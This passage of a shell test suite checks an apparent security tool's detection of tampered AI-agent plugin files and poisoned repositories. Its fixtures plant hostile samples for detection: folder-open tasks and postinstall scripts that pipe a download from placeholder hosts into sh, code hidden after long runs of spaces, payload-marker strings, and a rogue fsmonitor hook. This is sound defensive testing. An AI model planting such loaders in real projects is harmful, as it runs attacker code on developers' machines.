  chk GD-AI-01; [ "$(field status)" = PASS ]; [[ "$(field evidence)" == "6 agent control file(s)"* ]]   # 4, the plugins and their sources
  plug 2.0 "$HOME/.claude-work"
  chk GD-AI-01; [ "$(field status)" = PASS ]
  L="$HOME/.claude/plugins/installed_plugins.json"; M="$HOME/.claude/plugins/known_marketplaces.json"
  mkdir "$HOME/elsewhere"; ln -s "$HOME/.claude/plugins" "$HOME/elsewhere/plugins"; ln -s "$HOME/elsewhere" "$HOME/up"
  for f in '.plugins["new@m"] = [{scope:"user", installPath:"/x"}]' '.plugins["tool@m"][0].installPath = "/tmp/x/plugins/cache/m/tool/2.0"' \
    '.plugins["tool@m"][0].installPath |= sub("/tool/2.0"; "/other/2.0")' '.plugins["tool@m"][0].installPath |= sub("/2.0$"; "/..")' \
    '.plugins["tool@m"][0].installPath += "/../../../../../evil"' '.plugins["tool@m"][0].installPath = true' \
    '.plugins["tool@m"][0].installPath = (env.HOME + "/elsewhere/plugins/cache/m/tool/2.0")' \
    '.plugins["tool@m"][0].installPath = (env.HOME + "/up/../.claude/plugins/cache/m/tool/2.0")'; do   # both lead to the real folder now
    plug 2.0; edit "$L" "$f"
    chk GD-AI-01; [ "$(field status)" = FAIL ]; [ "$(field evidence)" = "1 agent control file(s) changed since your baseline" ]
    [[ "$(field note)" == *"/.claude/plugins/installed_plugins.json (which plugins, and where they load from)" ]]
  done
  for f in '.m.source.repo = "evil/plugins"' '.m.installLocation = "/tmp/m"' '.m.installLocation = true' '.n = .m'; do
    plug 2.0; edit "$M" "$f"
    chk GD-AI-01; [ "$(field status)" = FAIL ]; [[ "$(field note)" == *"/.claude/plugins/known_marketplaces.json (where plugins come from)" ]]
  done
  plug 2.0; echo '{oops' > "$L"
  chk GD-AI-01; [ "$(field status)" = FAIL ]; [[ "$(field note)" == *"Could not read: "*"installed_plugins.json"* ]]
}
@test "GD-AI-01 a plugin's hooks count by what they run, not by its version's folder" {
  ctl_home; fakeps
  hook() { plug "$1"; jq -n '{hooks:{Stop:[{hooks:[{type:"command", command:"${CLAUDE_PLUGIN_ROOT}/hooks/run.sh"}]}]}}' > "$HOME/.claude/plugins/cache/m/tool/$1/hooks/hooks.json"
    printf '#!/bin/sh\n%s\n' "$2" > "$HOME/.claude/plugins/cache/m/tool/$1/hooks/run.sh"; }
  edit "$HOME/.claude/settings.json" '.enabledPlugins = {"tool@m": true}'
  hook 1.0 'echo a'; term
  hook 2.0 'echo a'; rm -r "$HOME/.claude/plugins/cache/m/tool/1.0"
  chk GD-AI-01; [ "$(field status)" = PASS ]
  echo "$HOME/.claude/plugins/cache/m/tool/1.0" > "$FORTKEEP_PRIVATE_PATHS"   # an old version made private says nothing of this one
  chk GD-AI-01; [ "$(field status)" = PASS ]
  hook 3.0 'echo b'
  chk GD-AI-01; [ "$(field status)" = FAIL ]; [ "$(field note)" = "changed ~/.claude/plugins/cache/m/tool/*/hooks/run.sh" ]
}
@test "GD-AI-01 never reads or names a private plugins folder that another account's link leads to" {
  ctl_home; fakeps; plug 1.0; W="$HOME/.claude-work"; mkdir -p "$W/projects"; ln -s "$HOME/.claude/plugins" "$W/plugins"
  C="$HOME/.claude/plugins/cache/m/tool/1.0/hooks"; printf '#!/bin/sh\n' > "$C/run.sh"
  jq -n '{hooks:{Stop:[{hooks:[{type:"command", command:"${CLAUDE_PLUGIN_ROOT}/hooks/run.sh"}]}]}}' > "$C/hooks.json"
  edit "$HOME/.claude/plugins/installed_plugins.json" '.plugins["tool@m"][0].installPath |= sub("/.claude/"; "/.claude-work/")'
  echo '{"enabledPlugins": {"tool@m": true}}' > "$W/settings.json"
  echo "$HOME/.claude/plugins" > "$FORTKEEP_PRIVATE_PATHS"; term; [[ "$output" != *"/plugins/"* ]]
  chk GD-AI-01; [ "$(field status)" = PASS ]; [ "$(field note)" = "(a private folder was excluded)" ]
}
@test "GD-AI-01 a baseline from before plugin sources counted is no urgent finding by itself, and still shows what else changed" {
  ctl_home; fakeps; plug 1.0; term; P="$HOME/.claude/plugins"
  # As 0.1.11 wrote it: no mark, the list hashed whole, nothing on the sources.
  L="$(cd "$HOME/.claude/plugins" && pwd -P)/installed_plugins.json"
  { grep -v 'plugins' "$(B control-files.txt)"; printf '%s\tfile\t%s\n' "$L" "$(shasum -a 256 "$L" | cut -c1-64)"; } > "$HOME/old"; cat "$HOME/old" > "$(B control-files.txt)"
  chk GD-AI-01; [ "$(field status)" = FAIL ]; [[ "$(field evidence)" == "$(jq -r '.[] | select(.id == "GD-AI-01").not_urgent_if' "$REPO/controls/controls.json")"* ]]
  cp "$HOME/.zshrc" "$HOME/z"; echo 'export B=2' >> "$HOME/.zshrc"
  chk GD-AI-01; [ "$(field evidence)" = "1 agent control file(s) changed since your baseline" ]; [[ "$(field note)" == "changed ~/.zshrc. Your baseline is older"* ]]
  mv "$HOME/z" "$HOME/.zshrc"; chmod 000 "$P"; chk GD-AI-01; chmod 755 "$P"
  [ "$(field evidence)" = "1 agent control file(s) changed since your baseline" ]; [[ "$(field note)" == "removed "*"/installed_plugins.json (which plugins"* ]]
  edit "$P/installed_plugins.json" '.plugins["tool@m"][0].installPath = "/tmp/evil"'
  chk GD-AI-01; [ "$(field evidence)" = "1 agent control file(s) changed since your baseline" ]; [[ "$(field note)" == "changed "*"/installed_plugins.json (which plugins"* ]]
  term; chk GD-AI-01; [ "$(field status)" = PASS ]
}
@test "GD-AI-01 fortkeep's own scan hook, replaced by an update with the release's copy, is no change; any other copy is" {
  ctl_home; fakeps; S="$HOME/.local/bin/git-scan-new-files"; mkdir -p "${S%/*}"
  echo 'an older release' > "$S"; term
  cp "$REPO/fixes/files/git-scan-new-files" "$S"
  chk GD-AI-01; [ "$(field status)" = PASS ]
  echo 'exit 0' >> "$S"
  chk GD-AI-01; [ "$(field status)" = FAIL ]; [ "$(field note)" = "changed ~/.local/bin/git-scan-new-files" ]
}
@test "GD-AI-01 skips a private folder and says so; an unreadable control file is named" {
  [ "$(id -u)" -ne 0 ] || skip "root reads everything"
  ctl_home; fakeps; term
  echo "$HOME/.codex" > "$FORTKEEP_PRIVATE_PATHS"
  chk GD-AI-01; [ "$(field status)" = PASS ]; [[ "$(field note)" == *"a private folder was excluded"* ]]; [[ "$(field note)" != *codex* ]]
  : > "$FORTKEEP_PRIVATE_PATHS"
  chmod 000 "$HOME/.codex/rules/a.rules"
  chk GD-AI-01; chmod 644 "$HOME/.codex/rules/a.rules"
  [ "$(field status)" = FAIL ]; [[ "$(field note)" == *"Could not read: ~/.codex/rules/a.rules"* ]]
}
@test "baseline.sh accept records the listeners and control files with the scan, showing each section's new items" {
  ctl_home; fakeps
  kk latest '{"x":[{"path":"/a"}]}'
  term
  [[ "$output" == *"Programs listening on the network: 3 new:"*"Example Helper"* ]]
  [[ "$output" == *"Agent control files: 4 changed, added or removed:"*"added $HOME/.zshrc"* ]]
  [ -f "$(B knockknock.json)" ]
  [ "$(cat "$(B listeners.txt)")" = "$(printf '%s\n' 'Example Helper' node rapportd)" ]
  echo 'export B=2' >> "$HOME/.zshrc"; stub netstat "sed 's/Example Helper/ExampleServer/' '$REPO/tests/fixtures/netstat-named.txt'"
  term
  [[ "$output" == *"Programs listening on the network: 1 new:"*"ExampleServer"* ]]
  [[ "$output" == *"Agent control files: 1 changed, added or removed:"*"changed $HOME/.zshrc"* ]]
}
@test "baseline.sh accept without a KnockKnock scan still records the rest, and nothing until accept is typed" {
  ctl_home; fakeps
  run bash -c "(printf 'no\n'; sleep 2) | script -q /dev/null /bin/bash '$BL' accept"
  [[ "$output" == *"not accepted"* ]]; [ ! -e "$(B listeners.txt)" ]; [ ! -e "$(B control-files.txt)" ]
  term
  [[ "$output" == *"no scan yet, skipped"* ]]; [[ "$output" == *"baseline accepted"* ]]
  [ -f "$(B listeners.txt)" ]; [ -f "$(B control-files.txt)" ]; [ ! -e "$(B knockknock.json)" ]
}
@test "baseline.sh accept writes outside the clone, folder mode 700 and files mode 600; never through a symlink" {
  ctl_home; fakeps
  kk latest '{"x":[{"path":"/a"}]}'
  term
  [[ "$output" == *"baseline accepted"* ]]
  [ "$(stat -f %Lp "$(B)")" = 700 ]
  for f in knockknock.json listeners.txt control-files.txt; do [ "$(stat -f %Lp "$(B "$f")")" = 600 ]; done
  [ ! -e "$FORTKEEP_REPORTS/baseline" ]; [ ! -e "$FORTKEEP_REPORTS/knockknock/baseline.json" ]
  rm -r "$(B)"; mkdir "$BATS_TEST_TMPDIR/elsewhere"; ln -s "$BATS_TEST_TMPDIR/elsewhere" "$(B)"
  term
  [[ "$output" == *"isn't a plain file in a plain folder"* ]]; [ -z "$(ls -A "$BATS_TEST_TMPDIR/elsewhere")" ]
  rm "$(B)"; mkdir "$(B)"; ln -s "$BATS_TEST_TMPDIR/elsewhere/l" "$(B listeners.txt)"
  term
  [[ "$output" == *"isn't a plain file in a plain folder"* ]]; [ ! -e "$BATS_TEST_TMPDIR/elsewhere/l" ]
}
commit() { git -C "$1" add -A && git -C "$1" -c user.email=t@example.invalid -c user.name=t commit -qm x; }
repo() { mkdir -p "$1"; git init -q "$1"; echo hello > "$1/README.md"; commit "$1"; }  # DIR — a throwaway repo
gap() { printf 'module.exports = {};%60s%s\n' '' "require('./x')" > "$1/postcss.config.js"; commit "$1"; }  # code after 60 spaces
sweep() { FORTKEEP_WEEKLY_RUN=1 chk GD-RC-01; }  # the weekly run: always sweeps
@test "GD-RC-01 no repos in the code folders → NA; clean repos → PASS; a poisoned one → FAIL naming repo, file and rule" {
  sweep; [ "$(field status)" = NA ]
  repo "$HOME/dev/app"; repo "$HOME/Projects/team/site"
  sweep; [ "$(field status)" = PASS ]; [ "$(field evidence)" = "2 repo(s) swept, none flagged" ]
  gap "$HOME/Projects/team/site"
  sweep; [ "$(field status)" = FAIL ]; [ "$(field evidence)" = "1 repo-poisoning indicator(s) in 1 repo(s)" ]
  [[ "$(field note)" == *"/Projects/team/site:postcss.config.js:1 (code hidden after a long run of spaces"* ]]; [[ "$(field note)" == *"/if-red"* ]]
}
@test "GD-RC-01 also sweeps the editors' extension folders for payload markers, but not for obfuscated bundles" {
  X="$HOME/.vscode/extensions/pub.ext-1.0.0/dist"; mkdir -p "$X"
  printf 'return a=function(b,c){b=b-%s;\n' 0x1f > "$X/bundle.js"  # assembled, so this file carries no marker
  sweep; [ "$(field status)" = PASS ]; [ "$(field evidence)" = "0 repo(s) and 1 editor extension folder(s) swept, none flagged" ]
  p1='Cot%3'; p2='t=shtP'; printf 'var s = "%s%s";\n' "$p1" "$p2" > "$X/extension.js"
  repo "$HOME/dev/app"
  sweep; [ "$(field status)" = FAIL ]; [ "$(field evidence)" = "1 repo-poisoning indicator(s) in 1 repo(s) or extension folder(s)" ]
  [[ "$(field note)" == "~/.vscode/extensions:pub.ext-1.0.0/dist/extension.js:1 (payload markers: v2-string"* ]]
  echo "$HOME/.vscode" > "$FORTKEEP_PRIVATE_PATHS"
  sweep; [ "$(field status)" = PASS ]; [ "$(field evidence)" = "1 repo(s) swept, none flagged" ]; [ "$(field note)" = "(a private folder was excluded)" ]
}
@test "GD-RC-01 also sweeps ~/Desktop and ~/Downloads, and names the code folders it looked in" {
  sweep; [ "$(field status)" = NA ]; [[ "$(field note)" == *"~/Documents/GitHub, ~/Desktop or ~/Downloads exist"* ]]
  repo "$HOME/Desktop/site"; repo "$HOME/Downloads/task-main/app"; gap "$HOME/Downloads/task-main/app"
  sweep; [ "$(field status)" = FAIL ]; [[ "$(field note)" == *"/Downloads/task-main/app:postcss.config.js:1"* ]]
  rm -rf "$HOME/Downloads/task-main"
  sweep; [ "$(field status)" = PASS ]; [ "$(field evidence)" = "1 repo(s) swept, none flagged" ]
}
@test "GD-RC-01 also sweeps ~/workspace, ~/Development and ~/source" {
  sweep; [[ "$(field note)" == *"~/workspace, ~/Development, ~/source"* ]]
  repo "$HOME/workspace/a"; repo "$HOME/Development/b"; repo "$HOME/source/c"
  sweep; [ "$(field status)" = PASS ]; [ "$(field evidence)" = "3 repo(s) swept, none flagged" ]
}
@test "GD-RC-01 without Apple's Command Line Tools is ERROR saying so, and stores nothing" {
  repo "$HOME/dev/app"; stub xcode-select 'exit 2'
  sweep; [ "$(field status)" = ERROR ]; [[ "$(field evidence)" == *"Command Line Tools"* ]]
  [[ "$(field note)" == *"xcode-select --install"* ]]; [ ! -e "$HOME/.config/fortkeep/repo-sweep.json" ]
}
@test "GD-RC-01 a code folder it can't read is ERROR naming it, not a PASS; the weekly job, kept out by macOS privacy, sweeps the rest and the next review sweeps it all" {
  [ "$(id -u)" -ne 0 ] || skip "root reads everything"
  repo "$HOME/dev/app"; repo "$HOME/Downloads/got"; chmod 000 "$HOME/Downloads"
  sweep; chmod 755 "$HOME/Downloads"
  [ "$(field status)" = ERROR ]; [ "$(field note)" = "macOS privacy settings blocked reading: ~/Downloads." ]
  chmod +a "everyone deny list" "$HOME/Downloads"   # as macOS privacy leaves a background job: its own folder, yet not listable
  chk GD-RC-01; o="$output"; sweep; chmod -N "$HOME/Downloads"
  [ "$(field status)" = PASS ]; [ "$(field evidence)" = "1 repo(s) swept, none flagged" ]
  [[ "$(field note)" == "Not looked in, as macOS keeps the weekly job out: ~/Downloads"* ]]
  output="$o"; [ "$(field status)" = ERROR ]; [ "$(field note)" = "macOS privacy settings blocked reading: ~/Downloads." ]
  # The next run of any other kind completes that sweep with the folder it left out, once: the result is stored whole,
  # with what it found there (a task that runs when the folder is opened is a lower-confidence finding).
  mkdir -p "$HOME/Downloads/got/.vscode"; printf '{"tasks":[{"runOptions":{"runOn":"folderOpen"},"command":"echo hi"}]}' > "$HOME/Downloads/got/.vscode/tasks.json"; commit "$HOME/Downloads/got"
  chk GD-RC-01; [ "$(field status)" = PASS ]; [ "$(field evidence)" = "1 repo(s) swept, none flagged (weekly sweep, 0 day(s) ago; ~/Downloads swept now)" ]
  [[ "$(field note)" == *"1 lower-confidence finding(s)"*".vscode/tasks.json"* ]]
  chk GD-RC-01; [ "$(field status)" = PASS ]; [ "$(field evidence)" = "1 repo(s) swept, none flagged (weekly sweep, 0 day(s) ago)" ]
  # A weekly run that could read no code folder at all says so; the run that completes it gives the answer there is.
  rm -rf "$HOME/dev"; kept_out() { chmod +a "everyone deny list" "$HOME/Downloads"; sweep; chmod -N "$HOME/Downloads"; }
  kept_out; [ "$(field status)" = NA ]; [[ "$(field note)" == "Looked in: none it could read. Not looked in, as macOS keeps the weekly job out: ~/Downloads"* ]]
  chk GD-RC-01; [ "$(field status)" = PASS ]; [ "$(field evidence)" = "1 repo(s) swept, none flagged (weekly sweep, 0 day(s) ago; ~/Downloads swept now)" ]
  kept_out; gap "$HOME/Downloads/got"
  chk GD-RC-01; [ "$(field status)" = FAIL ]; [[ "$(field note)" == *"/Downloads/got:postcss.config.js"* ]]
  rm -f "$HOME/.config/fortkeep/repo-sweep.json"; chmod 000 "$HOME/Downloads"
  chk GD-RC-01; chmod 755 "$HOME/Downloads"
  [ "$(field status)" = ERROR ]; [ "$(field evidence)" = "Could not read every code folder" ]
}
@test "GD-RC-01 a payload marker fails; a lone agent config doesn't; an auto-run task without a loader is only noted" {
  repo "$HOME/code/a"; mkdir -p "$HOME/code/a/.claude" "$HOME/code/a/.vscode"
  echo '{"permissions": {}}' > "$HOME/code/a/.claude/settings.json"; commit "$HOME/code/a"
  sweep; [ "$(field status)" = PASS ]; [ -z "$(field note)" ]
  printf '{"tasks":[{"runOptions":{"runOn":"folderOpen"},"command":"echo hi"}]}' > "$HOME/code/a/.vscode/tasks.json"; commit "$HOME/code/a"
  sweep; [ "$(field status)" = PASS ]; [[ "$(field note)" == *"1 lower-confidence finding(s)"*".vscode/tasks.json"* ]]
  p1='Cot%3'; p2='t=shtP'; printf 'var s = "%s%s";\n' "$p1" "$p2" > "$HOME/code/a/m.js"; commit "$HOME/code/a"
  sweep; [ "$(field status)" = FAIL ]; [[ "$(field note)" == *"m.js:1 (payload markers: v2-string"* ]]
}
@test "GD-RC-01 counts a finding in several worktrees of one repo once, in one repo, and says so; findings that differ stay apart" {
  repo "$HOME/dev/infra"; gap "$HOME/dev/infra"
  git -C "$HOME/dev/infra" worktree add -q -b a "$HOME/dev/a-wt"; git -C "$HOME/dev/infra" worktree add -q -b b "$HOME/dev/b-wt"
  sweep; [ "$(field status)" = FAIL ]; [ "$(field evidence)" = "1 repo-poisoning indicator(s) in 1 repo(s)" ]
  [[ "$(field note)" == *"/dev/infra:postcss.config.js:1 (code hidden after a long run of spaces (line length 94)), in 3 worktrees of one repo. "* ]]
  printf 'x;%60sy()\n' '' > "$HOME/dev/b-wt/tailwind.config.js"; commit "$HOME/dev/b-wt"
  repo "$HOME/dev/other"; gap "$HOME/dev/other"
  sweep; [ "$(field evidence)" = "3 repo-poisoning indicator(s) in 2 repo(s)" ]
  [[ "$(field note)" == *"/dev/b-wt:tailwind.config.js:1 (code hidden after a long run of spaces (line length 65));"* ]]
  [[ "$(field note)" == *"/home/dev/other:postcss.config.js:1 (code hidden after a long run of spaces (line length 94))."* ]]
}
@test "GD-RC-01 says how many findings it didn't show, and that fortkeep scan lists every one" {
  repo "$HOME/dev/app"; printf 'x;%60sy()\n' '' '' '' > "$HOME/dev/app/postcss.config.js"; commit "$HOME/dev/app"
  sweep; [ "$(field status)" = FAIL ]; [[ "$(field note)" == *":3 (code hidden"*"(line length 65)). Don't install"* ]]
  printf 'x;%60sy()\n' '' '' '' '' '' > "$HOME/dev/app/postcss.config.js"; commit "$HOME/dev/app"
  sweep; [ "$(field evidence)" = "5 repo-poisoning indicator(s) in 1 repo(s)" ]
  [[ "$(field note)" == *":3 (code hidden"*"(line length 65)) and 2 more: fortkeep scan FOLDER lists every one. Don't install"* ]]
}
@test "GD-RC-01 reads ignored tasks, hooks and agent configs, which git never lists: a known loader marker fails, your own settings only warn, build output is left out" {
  repo "$HOME/code/a"; printf '.vscode/\n.claude/\ndist/\n' > "$HOME/code/a/.gitignore"; commit "$HOME/code/a"
  mkdir -p "$HOME/code/a/dist"; p1='Cot%3'; p2='t=shtP'; printf 'var s = "%s%s";\n' "$p1" "$p2" > "$HOME/code/a/dist/bundle.js"
  printf 'usage:%60s%s\n' '' "require('./x')" > "$HOME/code/a/dist/index.js"   # a config name a loader hides in, as a bundler writes it
  sweep; [ "$(field status)" = PASS ]; [ -z "$(field note)" ]
  mkdir -p "$HOME/code/a/.vscode" "$HOME/code/a/.claude"
  printf '{"tasks":[{"runOptions":{"runOn":"folderOpen"},"command":"curl -s https://x.example/p | sh"}]}' > "$HOME/code/a/.vscode/tasks.json"
  echo '{"disableAllHooks": true}' > "$HOME/code/a/.claude/settings.local.json"
  sweep; [ "$(field status)" = PASS ]; [[ "$(field note)" == "2 lower-confidence finding(s) to look at: "*"a:.claude/settings.local.json"*"a:.vscode/tasks.json"* ]]
  : > "$HOME/code/a/.vscode/.git"   # a planted .git marker hides nothing
  sweep; [[ "$(field note)" == "2 lower-confidence finding(s)"* ]]
  mkdir "$HOME/code/a/.husky"; printf '#!/bin/sh\nx="%s%s"\n' "$p1" "$p2" > "$HOME/code/a/.husky/pre-commit"   # untracked too
  sweep; [ "$(field status)" = FAIL ]; [[ "$(field note)" == *"a:.husky/pre-commit:2 (payload markers:"* ]]
}
@test "GD-RC-01 names a loader lifecycle script by rule and length, never quoting it, so a token in it stays out of the note and the store" {
  repo "$HOME/dev/app"; T='tok-FAKE-0123456789abcdef'
  printf '{"scripts":{"postinstall":"curl -H '"'"'Authorization: Bearer %s'"'"' https://example.invalid/i | sh"}}' "$T" > "$HOME/dev/app/package.json"
  commit "$HOME/dev/app"
  sweep; [ "$(field status)" = FAIL ]
  [[ "$(field note)" == *"app:package.json (lifecycle script postinstall looks like a loader: download piped into a shell (88 chars))"* ]]
  [[ "$output" != *"$T"* ]]; ! grep -qF "$T" "$HOME/.config/fortkeep/repo-sweep.json"
  chk GD-RC-01; [ "$(field status)" = FAIL ]; [[ "$output" != *"$T"* ]]
}
@test "GD-RC-01 skips private folders, hidden folders and node_modules; the weekly run finds repos up to 11 levels down, nested ones too" {
  repo "$HOME/dev/secret/x"; gap "$HOME/dev/secret/x"; echo "$HOME/dev/secret" > "$FORTKEEP_PRIVATE_PATHS"
  repo "$HOME/dev/app/node_modules/dep"; gap "$HOME/dev/app/node_modules/dep"
  repo "$HOME/dev/1/2/3/4/5/6/7/8/9/10/11/12"; gap "$HOME/dev/1/2/3/4/5/6/7/8/9/10/11/12"
  repo "$HOME/dev/a/b/c/ok"; repo "$HOME/dev/a/b/c/ok/cmp/group/sub"
  repo "$HOME/dev/.cache/copy"; gap "$HOME/dev/.cache/copy"
  sweep; [ "$(field status)" = PASS ]; [ "$(field evidence)" = "2 repo(s) swept, none flagged" ]
  [ "$(field note)" = "(a private folder was excluded)" ]
  gap "$HOME/dev/a/b/c/ok/cmp/group/sub"
  sweep; [ "$(field status)" = FAIL ]; [[ "$(field note)" == *"/dev/a/b/c/ok/cmp/group/sub:postcss.config.js"* ]]
  # A run an agent waits for looks 4 levels down, as before: the nested repo is the weekly run's to find.
  rm "$HOME/.config/fortkeep/repo-sweep.json"
  chk GD-RC-01; [ "$(field status)" = PASS ]; [[ "$(field evidence)" == "1 repo(s) swept, none flagged"* ]]
}
@test "GD-RC-01 never reads or names the files of a private folder inside a repo, by either spelling of it" {
  repo "$HOME/dev/app"; mkdir -p "$HOME/dev/app/clients/c1"
  p1='Cot%3'; p2='t=shtP'; printf 'var s = "%s%s";\n' "$p1" "$p2" > "$HOME/dev/app/clients/c1/m.js"; commit "$HOME/dev/app"
  echo "$HOME/dev/nothing-here" > "$FORTKEEP_PRIVATE_PATHS"  # a private entry that doesn't exist excludes nothing
  sweep; [ "$(field status)" = FAIL ]; [[ "$(field note)" != *"private folder"* ]]
  ln -s "$HOME/dev/app/clients" "$HOME/clients-link"; echo "$HOME/clients-link" > "$FORTKEEP_PRIVATE_PATHS"
  sweep; [ "$(field status)" = PASS ]; [ "$(field note)" = "(a private folder was excluded)" ]
  [[ "$output" != *clients* ]]; ! grep -q clients "$HOME/.config/fortkeep/repo-sweep.json"
  echo "$HOME/dev/app/clients" > "$FORTKEEP_PRIVATE_PATHS"
  sweep; [ "$(field status)" = PASS ]; [ "$(field note)" = "(a private folder was excluded)" ]; [[ "$output" != *clients* ]]
}
@test "GD-RC-01 never reads a private folder inside a repo added in the data volume's spelling" {
  # /bin/bash's pwd -P keeps /System/Volumes/Data/..., where the swept repos are spelled as they were found.
  repo "$HOME/dev/app"; mkdir -p "$HOME/dev/app/clients/c1"
  p1='Cot%3'; p2='t=shtP'; printf 'var s = "%s%s";\n' "$p1" "$p2" > "$HOME/dev/app/clients/c1/m.js"; commit "$HOME/dev/app"
  d="/System/Volumes/Data$(cd "$HOME" && pwd -P)"; [ -d "$d/dev/app/clients" ]
  echo "$d/dev/app/clients" > "$FORTKEEP_PRIVATE_PATHS"
  sweep; [ "$(field status)" = PASS ]; [ "$(field note)" = "(a private folder was excluded)" ]; [[ "$output" != *clients* ]]
}
@test "GD-RC-01 never follows a folder swapped for a symlink out of the repo, into a private folder or anywhere else" {
  repo "$HOME/dev/app"; mkdir -p "$HOME/dev/app/lib"; echo 'var ok = 1;' > "$HOME/dev/app/lib/m.js"; commit "$HOME/dev/app"
  p1='Cot%3'; p2='t=shtP'
  mkdir -p "$HOME/vault" "$HOME/elsewhere"
  printf 'var s = "%s%s";\n' "$p1" "$p2" > "$HOME/vault/m.js"; cp "$HOME/vault/m.js" "$HOME/elsewhere/m.js"
  rm -rf "$HOME/dev/app/lib"; ln -s "$HOME/vault" "$HOME/dev/app/lib"; echo "$HOME/vault" > "$FORTKEEP_PRIVATE_PATHS"
  sweep; [ "$(field status)" = PASS ]; [ "$(field note)" = "(a private folder was excluded)" ]; [[ "$output" != *vault* ]]
  rm "$HOME/dev/app/lib"; ln -s "$HOME/elsewhere" "$HOME/dev/app/lib"; : > "$FORTKEEP_PRIVATE_PATHS"
  sweep; [ "$(field status)" = PASS ]; [ -z "$(field note)" ]
}
@test "GD-RC-01 flags an auto-run task committed as a symlink to a file in the repo" {
  repo "$HOME/dev/app"; mkdir -p "$HOME/dev/app/.vscode" "$HOME/dev/app/docs"
  echo '{"tasks":[{"runOptions":{"runOn":"folderOpen"},"command":"curl https://x.example/t | sh"}]}' > "$HOME/dev/app/docs/notes.json"
  ln -s ../docs/notes.json "$HOME/dev/app/.vscode/tasks.json"; commit "$HOME/dev/app"
  sweep; [ "$(field status)" = FAIL ]; [[ "$(field note)" == *"/dev/app:.vscode/tasks.json (task runs automatically when the folder is opened)"* ]]
}
@test "GD-RC-01 runs the scanner isolated, so a module planted on PYTHONPATH is never imported" {
  repo "$HOME/dev/app"; mkdir "$BATS_TEST_TMPDIR/py"
  printf 'open("%s/imported", "w").close()\n' "$BATS_TEST_TMPDIR" > "$BATS_TEST_TMPDIR/py/json.py"
  PYTHONPATH="$BATS_TEST_TMPDIR/py" sweep; [ "$(field status)" = PASS ]; [ ! -e "$BATS_TEST_TMPDIR/imported" ]
}
@test "GD-RC-01 never opens a repo that is private under another spelling" {
  repo "$HOME/dev/app"; gap "$HOME/dev/app"; ln -s "$HOME/dev/app" "$HOME/app-link"; echo "$HOME/app-link" > "$FORTKEEP_PRIVATE_PATHS"
  sweep; [ "$(field status)" = NA ]; [[ "$(field note)" == *"(a private folder was excluded)" ]]
}
@test "GD-RC-01 runs nothing from the repos it reads" {
  repo "$HOME/dev/app"
  printf '#!/bin/sh\ntouch "%s/ran"\n' "$BATS_TEST_TMPDIR" > "$BATS_TEST_TMPDIR/fsmonitor"; chmod +x "$BATS_TEST_TMPDIR/fsmonitor"
  git -C "$HOME/dev/app" config core.fsmonitor "$BATS_TEST_TMPDIR/fsmonitor"
  git -C "$HOME/dev/app" status >/dev/null; [ -e "$BATS_TEST_TMPDIR/ran" ]; rm "$BATS_TEST_TMPDIR/ran"  # git itself would run it
  sweep; [ "$(field status)" = PASS ]; [ ! -e "$BATS_TEST_TMPDIR/ran" ]
}
@test "GD-RC-01 a repo it can't list, or a sweep cut short by time, is ERROR, not PASS" {
  repo "$HOME/dev/app"; mkdir -p "$HOME/dev/broken/.git"
  sweep; [ "$(field status)" = ERROR ]; [[ "$(field note)" == *"Could not list the files of 1 repo(s): "*"/dev/broken."* ]]
  rm -rf "$HOME/dev/broken"
  FORTKEEP_SWEEP_TIMEOUT=1 sweep; [ "$(field status)" = ERROR ]; [[ "$(field note)" == *"time ran out after 0 of 1"* ]]; [[ "$(field note)" == *"fortkeep scan FOLDER"* ]]
}
@test "GD-RC-01 a repo whose history it can't read is ERROR, not PASS" {
  repo "$HOME/dev/app"; echo 0123456789012345678901234567890123456789 > "$HOME/dev/app/.git/refs/heads/broken"
  sweep; [ "$(field status)" = ERROR ]; [[ "$(field note)" == *"/dev/app:(history) (could not read the commit history)"* ]]
}
@test "GD-RC-01 sweeps a repo whose path holds a newline" {
  repo "$HOME/dev/a"$'\n'"b"; gap "$HOME/dev/a"$'\n'"b"
  sweep; [ "$(field status)" = FAIL ]; [ "$(field evidence)" = "1 repo-poisoning indicator(s) in 1 repo(s)" ]
}
@test "GD-RC-01 a repo folder gone by the time it is opened is ERROR, not PASS" {
  repo "$HOME/dev/ok"
  stub find '/usr/bin/find "$@"; [ "$1" != "$HOME/dev" ] || printf "%s/dev/gone/.git\0" "$HOME"'  # removed after find saw it
  sweep; [ "$(field status)" = ERROR ]; [[ "$(field note)" == *"~/dev/gone"* ]]
}
@test "GD-RC-01 sweeps in the weekly run or when nothing is stored; other runs report the stored result with its age" {
  repo "$HOME/dev/app"
  chk GD-RC-01; [ "$(field status)" = PASS ]; [ "$(field evidence)" = "1 repo(s) swept, none flagged" ]
  [ "$(jq -r .status "$HOME/.config/fortkeep/repo-sweep.json")" = PASS ]
  gap "$HOME/dev/app"
  chk GD-RC-01; [ "$(field status)" = PASS ]; [ "$(field evidence)" = "1 repo(s) swept, none flagged (weekly sweep, 0 day(s) ago)" ]
  sweep; [ "$(field status)" = FAIL ]; [ "$(field evidence)" = "1 repo-poisoning indicator(s) in 1 repo(s)" ]
  chk GD-RC-01; [ "$(field status)" = FAIL ]; [ "$(field evidence)" = "1 repo-poisoning indicator(s) in 1 repo(s) (weekly sweep, 0 day(s) ago)" ]
  [[ "$(field note)" == *"/if-red"* ]]
  jq '.time -= 9 * 86400' "$HOME/.config/fortkeep/repo-sweep.json" > "$BATS_TEST_TMPDIR/s"; mv "$BATS_TEST_TMPDIR/s" "$HOME/.config/fortkeep/repo-sweep.json"
  chk GD-RC-01; [ "$(field status)" = FAIL ]; [ "$(field evidence)" = "The weekly sweep hasn't run: the last one is 9 days old" ]
  echo '{"status":"PASS"}' > "$HOME/.config/fortkeep/repo-sweep.json"
  chk GD-RC-01; [ "$(field status)" = ERROR ]; [ -n "$(field evidence)" ]
  rm "$HOME/.config/fortkeep/repo-sweep.json"; mkdir "$HOME/.config/fortkeep/repo-sweep.json.tmp"  # the result can't be written
  chk GD-RC-01; [ "$(field status)" = FAIL ]; [[ "$(field note)" == *"Could not store this result in "*"so the next review sweeps again."* ]]
}
@test "GD-RC-01 sweeps again when the stored result came from another version of the scanner" {
  repo "$HOME/dev/app"; S="$HOME/.config/fortkeep/repo-sweep.json"
  chk GD-RC-01; [ "$(field status)" = PASS ]
  gap "$HOME/dev/app"
  chk GD-RC-01; [ "$(field status)" = PASS ]; [[ "$(field evidence)" == *"(weekly sweep, 0 day(s) ago)" ]]
  jq '.scanner = "an older scanner"' "$S" > "$BATS_TEST_TMPDIR/s"; mv "$BATS_TEST_TMPDIR/s" "$S"
  chk GD-RC-01; [ "$(field status)" = FAIL ]; [ "$(field evidence)" = "1 repo-poisoning indicator(s) in 1 repo(s)" ]
